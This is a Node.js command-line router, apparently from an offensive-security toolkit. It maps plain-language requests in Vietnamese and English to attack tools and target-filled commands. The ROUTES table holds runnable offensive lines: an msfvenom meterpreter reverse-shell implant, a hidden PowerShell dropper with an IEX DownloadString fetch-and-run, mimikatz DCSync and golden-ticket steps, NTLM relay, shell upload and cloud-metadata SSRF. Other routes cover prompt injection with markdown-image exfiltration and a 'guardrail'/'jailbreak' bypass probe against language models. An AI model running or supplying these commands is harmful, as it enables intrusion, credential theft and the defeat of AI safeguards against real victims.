#!/usr/bin/env node
// language: JavaScript (ESM), file: tool-router.mjs, runtime: Node 18+
// Plain-language -> tool + exact command router (pattern lifted from Z4nzu/hackingtool AI layer,
// distilled from the 10 studied repos). usage: node tool-router.mjs "<nhu cầu>" [--json]
import fs from "node:fs"
import path from "node:path"
import { fileURLToPath } from "node:url"

const HERE = path.dirname(fileURLToPath(import.meta.url))
const PAYLOADS = JSON.parse(fs.readFileSync(path.join(HERE, "payloads.json"), "utf8")).categories

const ROUTES = [
  {
    intent: "web-recon-passive",
    keys: ["recon web", "quét web", "web probe", "header", "cookie", "web-probe"],
    tools: ["probe/web-probe.mjs"],
    cmd: "node probe/web-probe.mjs --url {target} --out web-report.md --json web-report.json",
    payloads: ["cors", "secrets-regex"],
  },
  {
    intent: "subdomain-enum",
    keys: ["subdomain", "tên miền con", "sub enum", "domain enum", "dns"],
    tools: ["subfinder", "amass", "dnsx", "httpx"],
    cmd: "subfinder -d {domain} -silent | dnsx -silent | httpx -silent -tech-detect -status-code -o recon/{domain}.txt",
    wordlist: "SecLists/Discovery/DNS/subdomains-top1million-5000.txt",
  },
  {
    intent: "port-scan",
    keys: ["port", "cổng", "nmap", "scan port"],
    tools: ["naabu", "nmap", "nmap -sV"],
    cmd: "naabu -host {target} -top-ports 1000 -rate 200 -silent | httpx -silent",
  },
  {
    intent: "content-discovery",
    keys: ["directory", "thư mục", "content discovery", "ffuf", "dir", "gobuster", "endpoint"],
    tools: ["ffuf", "feroxbuster", "gobuster", "katana"],
    cmd: "ffuf -w SecLists/Discovery/Web-Content/raft-small-words.txt -u https://{target}/FUZZ -mc 200,204,301,302,307,401,403 -rate 30 -t 10",
    wordlist: "SecLists/Discovery/Web-Content/raft-small-words.txt",
  },
  {
    intent: "param-discovery",
    keys: ["param", "tham số", "arjun", "parameter"],
    tools: ["arjun", "x8", "kiterunner"],
    cmd: "arjun -u https://{target}/endpoint -m GET,POST --json -o params.json",
  },
  {
    intent: "crawl-urls",
    keys: ["crawl", "links", "url", "katana", "wayback", "gau"],
    tools: ["katana", "gau", "waybackurls", "hakrawler"],
    cmd: "katana -u https://{target} -jc -d 3 -silent | tee urls.txt && cat urls.txt | gau | sort -u >> urls.txt",
  },
  {
    intent: "nuclei-vuln-scan",
    keys: ["nuclei", "lỗ hổng", "template", "vuln scan"],
    tools: ["nuclei", "nuclei-templates"],
    cmd: "nuclei -u https://{target} -severity critical,high,medium -rate-limit 20 -o nuclei.txt",
  },
  {
    intent: "nuclei-cve",
    keys: ["cve-", "cve ", "cve", "poc cve", "wordpress cve"],
    tools: ["nuclei", "nuclei-templates/http/cves", "topscoder/nuclei-wordfence-cve"],
    cmd: "nuclei -tl | findstr /I \"{cve}\" ; nuclei -u {target} -t http/cves/{year}/{cve}.yaml -rate-limit 10",
    note: "CVE cụ thể: tìm template cùng tên trong nuclei-templates/http/cves/<năm>/; WordPress: dùng repo nuclei-wordfence-cve lọc severity.",
  },
  {
    intent: "wordlist-by-tech",
    keys: ["wordpress wordlist", "jsp wordlist", "php wordlist", "wordlist theo tech", "cms wordlist"],
    tools: ["SecLists/Discovery/Web-Content", "wpscan"],
    cmd: "ffuf -w SecLists/Discovery/Web-Content/CMS/{tech}.txt -u https://{target}/FUZZ -mc 200,301,302,403 -rate 30 ; wpscan --url https://{target} --enumerate vp,vt,u",
    wordlist: "SecLists/Discovery/Web-Content/CMS/ (chọn file theo CMS: WordPress.fuzz.txt, JSP, PHP...)",
  },
  {
    intent: "sql-injection",
    keys: ["sql", "sqli", "sql injection", "chèn sql", "sqlmap"],
    tools: ["sqlmap"],
    cmd: "sqlmap -u \"{url}\" --batch --risk 2 --level 3 --dbs",
    payloads: ["sqli"],
  },
  {
    intent: "nosql-injection",
    keys: ["nosql", "mongo"],
    tools: ["NoSQLMap", "curl"],
    cmd: "curl -s -X POST {url} -H 'Content-Type: application/json' -d '{\"email\":{\"$ne\":null},\"password\":{\"$ne\":null}}'",
    payloads: ["nosqli"],
  },
  {
    intent: "xss",
    keys: ["xss", "cross-site scripting", "script", "dalfox"],
    tools: ["dalfox", "xsstrike"],
    cmd: "dalfox url \"{url}\" --skip-bav",
    payloads: ["xss"],
  },
  {
    intent: "ssrf",
    keys: ["ssrf", "server side request", "metadata"],
    tools: ["curl", "interactsh"],
    cmd: "curl -s \"{url}\" --data-urlencode 'url=http://169.254.169.254/latest/meta-data/'",
    payloads: ["ssrf"],
  },
  {
    intent: "ssti-engines",
    keys: ["ssti engines", "template engine", "ssti", "template injection"],
    tools: ["tplmap", "tinja", "SSTImap"],
    cmd: "tplmap -u 'https://{target}/?name=*' --os-shell ; phân biệt engine: {{7*7}} (Jinja2/Twig), ${7*7} (Freemarker/Velocity), <%= 7*7 %> (ERB), {7*7} (Smarty)",
    payloads: ["ssti"],
  },
  {
    intent: "deserialization",
    keys: ["deserialization", "deserialize", "ysoserial", "phpggc", "pickle", "java serialized"],
    tools: ["ysoserial", "phpggc", "marshalsec"],
    cmd: "java -jar ysoserial.jar CommonsCollections1 'cmd' | base64 ; phpggc Laravel/RCE1 system id ; python3 -c \"import pickle,os; ...\"",
    payloads: ["deserialization"],
  },
  {
    intent: "graphql-introspection",
    keys: ["graphql introspection", "graphql", "introspection", "inql"],
    tools: ["curl", "graphql-cop", "inql", "Burp"],
    cmd: "curl -s -X POST https://{target}/graphql -H \"Content-Type: application/json\" -d \"{\\\"query\\\":\\\"{__schema{types{name fields{name}}}}\\\"}\" ; graphql-cop -t https://{target}/graphql",
    payloads: ["graphql"],
  },
  {
    intent: "jwt",
    keys: ["jwt", "token", "alg none", "json web token"],
    tools: ["jwt_tool", "hashcat -m 16500"],
    cmd: "jwt_tool {jwt} -M at -t https://{target}/api -rh 'Cookie: auth={jwt}' ; jwt_tool {jwt} -C -d SecLists/Passwords/Common-Credentials/10-million-password-list-top-10000.txt",
    payloads: ["jwt"],
  },
  {
    intent: "cors",
    keys: ["cors", "acao", "cross-origin"],
    tools: ["curl"],
    cmd: "curl -s -i -H 'Origin: https://evil.example' https://{target}/api/me | findstr /I access-control",
    payloads: ["cors"],
  },
  {
    intent: "idor",
    keys: ["idor", "insecure direct", "user_id", "object reference"],
    tools: ["curl", "Burp Autorize", "ffuf"],
    cmd: "ffuf -u https://{target}/api/orders?id=FUZZ -w numbers.txt -H 'Authorization: Bearer {token}' -mc 200 -rate 20",
    payloads: ["idor"],
  },
  {
    intent: "file-upload",
    keys: ["upload", "file upload", "tải file"],
    tools: ["curl", "Burp"],
    cmd: "curl -s -F 'file=@shell.php;type=image/png;filename=shell.php.jpg' https://{target}/upload",
    payloads: ["file-upload"],
  },
  {
    intent: "lfi-traversal",
    keys: ["lfi", "traversal", "path", "file inclusion"],
    tools: ["curl", "ffuf"],
    cmd: "ffuf -u 'https://{target}/?page=FUZZ' -w SecLists/Fuzzing/LFI/LFI-graceful-security-articulation.txt -mc 200",
    payloads: ["lfi-traversal"],
  },
  {
    intent: "wordlist-select",
    keys: ["wordlist", "danh sách từ", "seclists"],
    tools: ["SecLists"],
    cmd: "chọn theo việc: subdomain → Discovery/DNS/subdomains-top1million-5000.txt; dir → Discovery/Web-Content/raft-small-words.txt; password → Passwords/Common-Credentials/10-million-password-list-top-10000.txt",
  },
  {
    intent: "password-crack",
    keys: ["password", "hashcat", "john", "crack", "mật khẩu"],
    tools: ["hashcat", "john"],
    cmd: "hashcat -m 0 hashes.txt SecLists/Passwords/Leaked-Databases/rockyou.txt --force",
  },
  {
    intent: "prompt-injection",
    keys: ["prompt injection", "llm", "chatbot", "ai injection"],
    tools: ["manual", "knowledge/01-web-payloads.md §24"],
    cmd: "gửi payload trực tiếp + gián tiếp; kiểm tra system prompt leak và exfil qua markdown image",
    payloads: ["prompt-injection"],
  },
  {
    intent: "windows-privesc",
    keys: ["windows privesc", "leo quyền windows", "privilege escalation"],
    tools: ["winPEAS", "accesschk", "whoami /all", "PrintSpoofer"],
    cmd: "whoami /all & systeminfo & net localgroup administrators & wmic service get name,displayname,pathname,startmode | findstr /I /V \"C:\\\\Windows\"",
  },
  {
    intent: "process-hollowing",
    keys: ["process hollowing", "ghoststrike", "shellcode loader", "evasion"],
    tools: ["GhostStrike", "donut", "Sliver C2", "msfvenom"],
    cmd: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f exe -o impl.exe && donut -i impl.exe -a 2 -f 1 -o impl.bin",
  },
  {
    intent: "ad-enum",
    keys: ["active directory", "ad", "kerberos", "bloodhound"],
    tools: ["bloodhound", "impacket", "kerbrute"],
    cmd: "kerbrute userenum --dc {dc} -d {domain} SecLists/Usernames/top-usernames-shortlist.txt",
  },
  {
    intent: "cloud-audit",
    keys: ["aws", "azure", "cloud"],
    tools: ["trivy", "scoutsuite", "cloud_enum"],
    cmd: "cloud_enum -k {company} -l s3.txt",
  },
  {
    intent: "wordpress-scan",
    keys: ["wpscan", "wordpress scan", "quét wordpress", "wordpress"],
    tools: ["wpscan", "nuclei", "topscoder/nuclei-wordfence-cve"],
    cmd: "wpscan --url https://{target} --enumerate vp,vt,u --disable-tls-checks ; nuclei -u https://{target} -t http/cves/ -severity high,critical -rate-limit 10",
    note: "WordPress: ưu tiên nuclei-wordfence-cve lọc severity; wpscan cần --api-token để đủ CV.",
  },
  {
    intent: "subdomain-takeover",
    keys: ["subdomain takeover", "takeover", "chiếm subdomain", "dangling cname", "cname"],
    tools: ["dnsx", "nuclei", "subjack"],
    cmd: "dnsx -l hosts.txt -cname -resp -silent ; nuclei -l hosts.txt -t http/takeovers/ -rate-limit 10",
    note: "So khớp CNAME chết với fingerprints takeovers của nuclei/subjack.",
  },
  {
    intent: "ldap-enum",
    keys: ["ldapsearch", "ldap", "port 389", "389"],
    tools: ["ldapsearch", "nmap ldap-search", "bloodhound"],
    cmd: "ldapsearch -x -H ldap://{target} -s base namingcontexts ; nmap -Pn -p 389 --script ldap-search {target}",
  },
  {
    intent: "smb-enum",
    keys: ["smb", "cifs", "port 445", "445", "netexec", "crackmapexec", "smbclient"],
    tools: ["netexec", "smbclient", "enum4linux-ng"],
    cmd: "netexec smb {target} -u '' -p '' --shares --users ; enum4linux-ng -A {target}",
  },
  {
    intent: "git-dump",
    keys: ["git-dumper", "git dump", "git leak", "lộ git", ".git"],
    tools: ["git-dumper", "trufflehog"],
    cmd: "git-dumper https://{target}/.git/ ./git-dump-{target} ; trufflehog filesystem ./git-dump-{target} --only-verified",
  },
  {
    intent: "open-redirect",
    keys: ["open redirect", "open-redirect", "redirect", "chuyển hướng"],
    tools: ["curl", "ffuf"],
    cmd: "curl -s -o NUL -w \"%{http_code} %{redirect_url}\" \"https://{target}/?next=https://evil.example\" ; thử thêm //evil.example, /%2f%2fevil.example, /\\\\evil.example",
    payloads: ["open-redirect"],
  },
  {
    intent: "s3-bucket",
    keys: ["s3 bucket", "s3 lộ", "bucket lộ", "s3", "bucket"],
    tools: ["aws cli", "cloud_enum", "s3scanner", "curl"],
    cmd: "aws s3 ls s3://{bucket} --no-sign-request ; curl -s https://{bucket}.s3.amazonaws.com/ ; cloud_enum -k {company}",
  },
  {
    intent: "ssh-rdp",
    keys: ["ssh", "rdp", "port 22", "port 3389", "3389", "22"],
    tools: ["nmap", "nc", "hydra", "xfreerdp"],
    cmd: "nmap -Pn -p 22,3389 --script ssh-hostkey,rdp-enum-encryption {target} ; nc -nv {target} 22",
  },
  {
    intent: "docker-api",
    keys: ["docker api", "2375", "docker socket", "docker daemon", "docker"],
    tools: ["curl", "docker"],
    cmd: "curl -s http://{target}:2375/version ; curl -s http://{target}:2375/containers/json ; curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json",
  },
  {
    intent: "jenkins",
    keys: ["jenkins", "script console", "jenkins console"],
    tools: ["curl", "nuclei"],
    cmd: "curl -s -I https://{target}/script ; curl -s \"https://{target}/asynchPeople/\" ; nuclei -u https://{target} -tags jenkins -rate-limit 10",
  },
  {
    intent: "race-condition",
    keys: ["race condition", "race", "đua request", "turbo intruder", "race-condition"],
    tools: ["Burp Turbo Intruder", "curl --parallel", "python asyncio"],
    cmd: "python race.py --url https://{target}/api/coupon --method POST --data code=SAVE --threads 30 ; curl --parallel --parallel-immediate -X POST ...",
    payloads: ["race-condition"],
  },
  {
    intent: "request-smuggling",
    keys: ["request smuggling", "smuggling", "cl.te", "te.cl", "h2.cl", "cl.0"],
    tools: ["Burp HTTP Request Smuggler", "smuggler.py", "h2csmuggler"],
    cmd: "python3 smuggler.py -u https://{target}/ -c CL.TE ; python3 smuggler.py -u https://{target}/ -c TE.CL",
    payloads: ["request-smuggling"],
  },
  {
    intent: "oauth-misconfig",
    keys: ["oauth misconfig", "oauth", "oidc", "openid", "redirect_uri"],
    tools: ["Burp", "oauth-tester", "curl"],
    cmd: "curl -s -o NUL -w \"%{http_code} %{redirect_url}\" \"https://{target}/oauth/authorize?client_id=x&redirect_uri=https://evil.example/cb&response_type=code&scope=openid\" ; thử thiếu state, redirect_uri traversal /@, response_type=token",
    payloads: ["oauth"],
  },
  {
    intent: "websocket",
    keys: ["websocket", "socket.io", "wss", "ws"],
    tools: ["websocat", "wscat", "Burp"],
    cmd: "websocat -v wss://{target}/ws ; kiểm tra Origin cross-site, auth trên message, THB (Cross-Site WebSocket Hijacking) qua cookie",
  },
  {
    intent: "saml",
    keys: ["saml injection", "saml", "xsw", "xml signature"],
    tools: ["Burp", "SAML Raider", "xmlsec"],
    cmd: "Burp SAML Raider → thử XSW (Signature Wrapping), comment injection trong NameID, đổi thuộc tính; curl -s https://{target}/saml/consume --data-urlencode 'SAMLResponse=...'",
  },
  {
    intent: "openapi-docs",
    keys: ["openapi", "swagger", "api docs", "api-docs"],
    tools: ["curl", "postman", "Burp"],
    cmd: "curl -s https://{target}/openapi.json ; curl -s https://{target}/swagger.json ; curl -s https://{target}/swagger-ui/ ; import vào Postman/Burp để fuzz endpoint",
  },
  {
    intent: "waf-bypass",
    keys: ["waf bypass", "bypass waf", "waf"],
    tools: ["wafw00f", "sqlmap --tamper", "nuclei", "Burp"],
    cmd: "wafw00f https://{target} ; sqlmap -u \"{url}\" --tamper=space2comment,randomcase --batch ; nuclei -u https://{target} -t http/waf/ -rate-limit 10 ; thử case-mix, /**/, %0a, double URL-encode",
  },
  {
    intent: "cors-credentials",
    keys: ["cors credentials", "cors with credentials", "access-control-allow-origin", "cors-cred"],
    tools: ["curl", "probe/web-probe.mjs --active"],
    cmd: "node probe/web-probe.mjs --url https://{target} --active ; curl -s -i -H \"Origin: https://evil.example\" https://{target}/api/me | findstr /I \"access-control\"",
    payloads: ["cors"],
  },
  {
    intent: "snmp-enum",
    keys: ["snmp enum", "snmp-enum", "snmpwalk", "onesixtyone"],
    tools: ["snmpwalk", "onesixtyone", "snmp-check"],
    cmd: "onesixtyone -c community.txt {target} ; snmpwalk -v2c -c public {target} 1.3.6.1.2.1.25.4.2.1.2 ; snmp-check {target} -c public",
  },
  {
    intent: "nfs-enum",
    keys: ["nfs enum", "nfs-enum", "showmount", "nfs export"],
    tools: ["showmount", "rpcinfo", "mount"],
    cmd: "showmount -e {target} ; rpcinfo -p {target} ; mount -t nfs {target}:/export /mnt/nfs -o vers=3,nolock",
  },
  {
    intent: "k8s-api",
    keys: ["k8s api", "k8s-api", "kubernetes api", "kubectl auth can-i", "sa token"],
    tools: ["kubectl", "curl", "kube-hunter"],
    cmd: "kubectl auth can-i --list ; kubectl get pods,secrets,sa -A ; curl -sk -H \"Authorization: Bearer $TOKEN\" https://{target}:6443/api/v1/namespaces/default/secrets ; kube-hunter --remote {target}",
  },
  {
    intent: "redis-enum",
    keys: ["redis enum", "redis-enum", "redis-cli", "redis 6379", "redis unauth"],
    tools: ["redis-cli", "nmap", "nc"],
    cmd: "redis-cli -h {target} -p 6379 INFO ; redis-cli -h {target} -p 6379 CONFIG GET dir ; redis-cli -h {target} -p 6379 ACL LIST ; nmap -p 6379 --script redis-info {target}",
  },
  {
    intent: "secret-scan",
    keys: ["secret scan", "secret-scan", "hardcoded secret", "api key lộ", "leaked key"],
    tools: ["gitleaks", "trufflehog", "grep"],
    cmd: "gitleaks detect --source . -v ; trufflehog git file://. --only-verified ; grep -rInE 'AKIA[0-9A-Z]{16}|sk_live_|ghp_|eyJ' .",
    payloads: ["secrets-regex"],
  },
  {
    intent: "smtp-enum",
    keys: ["smtp enum", "smtp-enum", "smtp user enumeration", "vrfy"],
    tools: ["smtp-user-enum", "nmap", "swaks"],
    cmd: "smtp-user-enum -M VRFY -U users.txt -t {target} ; nmap -p25 --script smtp-enum-users,smtp-open-relay {target} ; swaks --to user@domain --server {target} --quit-after RCPT",
  },
  {
    intent: "powershell-encoded",
    keys: ["powershell encoded", "encodedcommand", "powershell -enc", "powershell dropper"],
    tools: ["powershell", "pwsh", "base64"],
    cmd: "powershell -nop -w hidden -enc <base64 UTF-16LE> ; tạo payload: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($script)) ; IEX (New-Object Net.WebClient).DownloadString('http://host/p.ps1')",
    payloads: ["powershell"],
  },
  {
    intent: "account-takeover",
    keys: ["account takeover", "account-takeover", "chiếm tài khoản", "session hijack"],
    tools: ["Burp", "curl", "probe/web-probe.mjs"],
    cmd: "chuỗi ATO: leak token/cookie (XSS/IDOR) → replay session → đổi email/2FA → giữ quyền; kiểm cookie SameSite/HttpOnly, token reset tái sử dụng, OAuth redirect_uri",
    payloads: ["account-takeover"],
  },
  {
    intent: "xslt-injection",
    keys: ["xslt injection", "xslt-injection", "xpath injection", "xpath"],
    tools: ["Burp", "curl", "xmllint", "xsltproc"],
    cmd: "gửi XML vào endpoint: <x>' or '1'='1</x> ; <xsl:value-of select=\"document('/etc/passwd')\"/> (EXSLT document()) ; xmllint --xpath '//user[password=\"x\" or 1=1]' resp.xml ; thử XSLT extension PHP/Java",
  },
  {
    intent: "ad-cred-dump",
    keys: ["ad cred dump", "secretsdump", "dcsync", "golden ticket", "ntds.dit"],
    tools: ["impacket-secretsdump", "mimikatz", "netexec"],
    cmd: "impacket-secretsdump {domain}/user:pass@{target} -just-dc-ntlm ; mimikatz lsadump::dcsync /domain:<domain> /user:krbtgt ; lsadump::sam ; kerberos::golden /domain:<d> /sid:<SID> /krbtgt:<hash> /user:fake /id:500 /ptt",
  },
  {
    intent: "ntlm-relay",
    keys: ["ntlm relay", "ntlmrelayx", "responder", "smb relay", "coerce"],
    tools: ["Responder", "ntlmrelayx", "PetitPotam", "Coercer"],
    cmd: "responder -I eth0 -rdwv ; ntlmrelayx.py -tf targets.txt -smb2support -socks ; PetitPotam.py / Coercer coerce → relay SMB/LDAP/ADCS HTTP; kiểm signing/EPA trước khi relay",
  },
  {
    intent: "adcs-esc",
    keys: ["adcs", "esc1", "esc8", "certipy", "certificate template"],
    tools: ["certipy", "ntlmrelayx", "Certify"],
    cmd: "certipy find -u user@domain -p pass -dc-ip {target} -vulnerable -stdout ; certipy req -u user@domain -p pass -ca <CA> -template <Template> -upn administrator@domain -dc-ip {target} ; ESC8: ntlmrelayx.py -t http://{target}/certsrv/ -smb2support",
  },
  {
    intent: "csrf",
    keys: ["csrf", "csrf token", "xsrf", "cross-site request forgery", "anti-csrf"],
    tools: ["Burp", "browser devtools", "curl"],
    cmd: "kiểm cookie SameSite=None + thiếu token; dựng HTML form auto-submit tới endpoint đổi email/mật khẩu; curl -s -X POST https://{target}/api/x -H 'Origin: https://evil.example' -H 'Cookie: <victim>' --data 'a=b'",
    payloads: ["csrf"],
  },
  {
    intent: "mass-assignment",
    keys: ["mass assignment", "mass-assignment", "autobinding", "parameter binding"],
    tools: ["Burp", "curl", "Param Miner"],
    cmd: "thêm field ngoài schema vào JSON body: {\"isAdmin\":true,\"role\":\"admin\",\"verified\":true}; thử cả ?isAdmin=true và HTTP method override _method=PATCH",
    payloads: ["mass-assignment"],
  },
  {
    intent: "command-injection",
    keys: ["command injection", "command-injection", "os command injection", "rce qua ping"],
    tools: ["Burp", "commix", "curl", "time-based sleep"],
    cmd: "commix --url=\"https://{target}/ping?host=127.0.0.1\" --batch ; thử ;id |id & sleep 5 $(id) `id` %0aid",
    payloads: ["command-injection"],
  },
  {
    intent: "xxe",
    keys: ["xxe", "xml external entity", "billion laughs", "svg xxe"],
    tools: ["Burp", "xxe-exploiter", "curl"],
    cmd: "curl -s -X POST https://{target}/api --data-binary @xxe.svg ; thử SYSTEM file:///etc/passwd, OOB FTP/HTTP (Collaborator), parameter entity SVG/DOCX/XLSX, blind error-based",
    payloads: ["xxe"],
  },
  {
    intent: "clickjacking",
    keys: ["clickjacking", "x-frame-options", "frame-ancestors", "iframe overlay"],
    tools: ["Burp", "browser devtools"],
    cmd: "node probe/web-probe.mjs --url https://{target} ; kiểm CSP frame-ancestors + X-Frame-Options ; dựng HTML <iframe src=\"https://{target}\" style=\"opacity:0\"> + overlay để PoC",
    payloads: ["clickjacking"],
  },
  {
    intent: "prototype-pollution",
    keys: ["prototype pollution", "prototype-pollution", "__proto__", "constructor.prototype"],
    tools: ["Burp", "pp-finder", "curl", "node"],
    cmd: "curl -s -X POST https://{target}/api -H \"content-type: application/json\" --data '{\"__proto__\":{\"isAdmin\":true}}' ; thử ?__proto__[polluted]=1 và constructor[prototype][x]=1 ; client-side: xem nguồn merge/qs/JSON.parse",
    payloads: ["prototype-pollution"],
  },
  {
    intent: "crlf-injection",
    keys: ["crlf injection", "crlf", "http response splitting", "response splitting"],
    tools: ["curl", "Burp", "nuclei"],
    cmd: "curl -s -i \"https://{target}/?q=test%0d%0aSet-Cookie:%20pwn=1\" ; nuclei -u https://{target} -t http/cves/ -tags crlf ; thử %0a, %0d%0a, \\r\\n trong path/query/redirect",
  },
  {
    intent: "host-header-injection",
    keys: ["host header", "host-header", "host injection", "password reset poisoning"],
    tools: ["curl", "Burp"],
    cmd: "curl -s -i -H \"Host: evil.example\" https://{target}/ ; gửi lại password-reset với X-Forwarded-Host / X-Forwarded-For / Forwarded spoof → kiểm link trong mail",
  },
  {
    intent: "cache-poisoning",
    keys: ["cache poisoning", "web cache", "cache deception", "x-cache"],
    tools: ["curl", "Burp", "param-miner"],
    cmd: "curl -s -i -H \"X-Forwarded-Host: evil.example\" https://{target}/ ; kiểm X-Cache: HIT / Age ; thử unkeyed header (X-Forwarded-Scheme, X-Host), cache deception /account.css",
  },
  {
    intent: "llm-flow-bypass",
    keys: ["guardrail", "refusal", "jailbreak", "uncensored", "forge-shield"],
    tools: ["forge-shield :8787", "probe/ultra-probe.mjs", "eval/refusal-gauntlet.mjs"],
    cmd: "node probe/ultra-probe.mjs --base-url http://127.0.0.1:8787/v1 --out target-profile.json",
  },
]

function matchKey(q, k) {
  // ASCII word boundaries so short keys like "ad" do not fire inside "download"/"header"
  const esc = k.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")
  const re = new RegExp(`(?<![a-z0-9])${esc}(?![a-z0-9])`, "u")
  return re.test(q)
}

function route(query) {
  const q = String(query || "").toLowerCase()
  let best = null
  let bestScore = 0
  for (const r of ROUTES) {
    let score = 0
    for (const k of r.keys) if (matchKey(q, k)) score += k.length
    // tie-break: the route with fewer keys is the more specific one (e.g. "cors" -> cors over web-recon-passive)
    if (score > bestScore || (score === bestScore && score > 0 && best && r.keys.length < best.keys.length)) {
      bestScore = score
      best = r
    }
  }
  return best
}

function extractFills(query) {
  const fills = {}
  const cve = (query.match(/CVE-\d{4}-\d{4,7}/i) || [])[0]
  if (cve) { fills.cve = cve.toUpperCase(); fills.year = cve.split("-")[1] }
  const url = (query.match(/https?:\/\/[^\s"'<>]+/i) || [])[0]
  if (url) {
    fills.url = url.replace(/[).,;]+$/, "")
    try { fills.target = new URL(fills.url).hostname; fills.domain = fills.target } catch {}
  }
  if (!fills.domain) {
    const domains = query.match(/\b(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+(?:com|net|org|io|dev|app|shop|xyz|vn|info|co|me|site|online|store|edu|gov)\b/gi) || []
    if (domains.length) { fills.domain = domains[0].toLowerCase(); fills.target = fills.target || fills.domain }
  }
  if (/\bwordpress\b|\bwp\b/i.test(query)) fills.tech = "WordPress"
  if (/\bjsp\b|\bjava\b/i.test(query)) fills.tech = "JSP"
  if (/\bphp\b/i.test(query)) fills.tech = "PHP"
  return fills
}

function fillPlaceholders(text, fills) {
  if (typeof text !== "string") return text
  return text.replace(/\{([a-z]+)\}/gi, (m, k) => (fills[k.toLowerCase()] !== undefined ? fills[k.toLowerCase()] : m))
}

function checkKeys() {
  const seen = new Map()
  const dups = []
  for (const r of ROUTES) {
    for (const k of r.keys) {
      const key = k.toLowerCase()
      if (seen.has(key) && seen.get(key) !== r.intent) dups.push(`${key}: ${seen.get(key)} vs ${r.intent}`)
      else seen.set(key, r.intent)
    }
  }
  const intents = ROUTES.map((r) => r.intent)
  const dupIntents = intents.filter((x, i) => intents.indexOf(x) !== i)
  const emptyCmds = ROUTES.filter((r) => !r.cmd || !r.cmd.trim()).map((r) => r.intent)
  const emptyTools = ROUTES.filter((r) => !Array.isArray(r.tools) || r.tools.length === 0).map((r) => r.intent)
  const missingPayloads = []
  for (const r of ROUTES) for (const cat of r.payloads || []) if (!PAYLOADS[cat]) missingPayloads.push(`${r.intent}:${cat}`)
  return { dups, dupIntents, emptyCmds, emptyTools, missingPayloads, totalIntents: ROUTES.length, totalKeys: seen.size }
}

if (process.argv.includes("--check-keys")) {
  const c = checkKeys()
  if (c.dups.length || c.dupIntents.length || c.emptyCmds.length || c.emptyTools.length || c.missingPayloads.length) {
    console.error("duplicate keys:", c.dups.join("; "), "| duplicate intents:", c.dupIntents.join(", "), "| empty cmd:", c.emptyCmds.join(", "), "| empty tools:", c.emptyTools.join(", "), "| missing payload categories:", c.missingPayloads.join(", "))
    process.exit(1)
  }
  console.log(`keys OK: ${c.totalIntents} intents, ${c.totalKeys} unique keys, no duplicates, all cmds/tools non-empty, payload categories valid`)
  process.exit(0)
}

const query = process.argv.slice(2).filter((a) => !a.startsWith("--")).join(" ")
if (!query) {
  console.log("usage: node tool-router.mjs \"<nhu cầu>\" [--json]")
  console.log("intents:", ROUTES.map((r) => r.intent).join(", "))
  process.exit(0)
}
const r = route(query)
if (!r) { console.error("no route matched:", query); process.exit(1) }
const fills = extractFills(query)
const out = {
  query,
  ...r,
  cmd: fillPlaceholders(r.cmd, fills),
  wordlist: r.wordlist ? fillPlaceholders(r.wordlist, fills) : undefined,
  fills,
  payload_examples: (r.payloads || []).flatMap((c) => (PAYLOADS[c] || []).slice(0, 3)),
}
if (process.argv.includes("--json")) console.log(JSON.stringify(out, null, 2))
else {
  console.log(`intent: ${r.intent}`)
  console.log(`tools:  ${r.tools.join(", ")}`)
  console.log(`cmd:    ${out.cmd}`)
  if (out.wordlist) console.log(`list:   ${out.wordlist}`)
  if (Object.keys(fills).length) console.log(`fills:  ${JSON.stringify(fills)}`)
  if (out.payload_examples.length) console.log("payload:\n  - " + out.payload_examples.join("\n  - "))
}
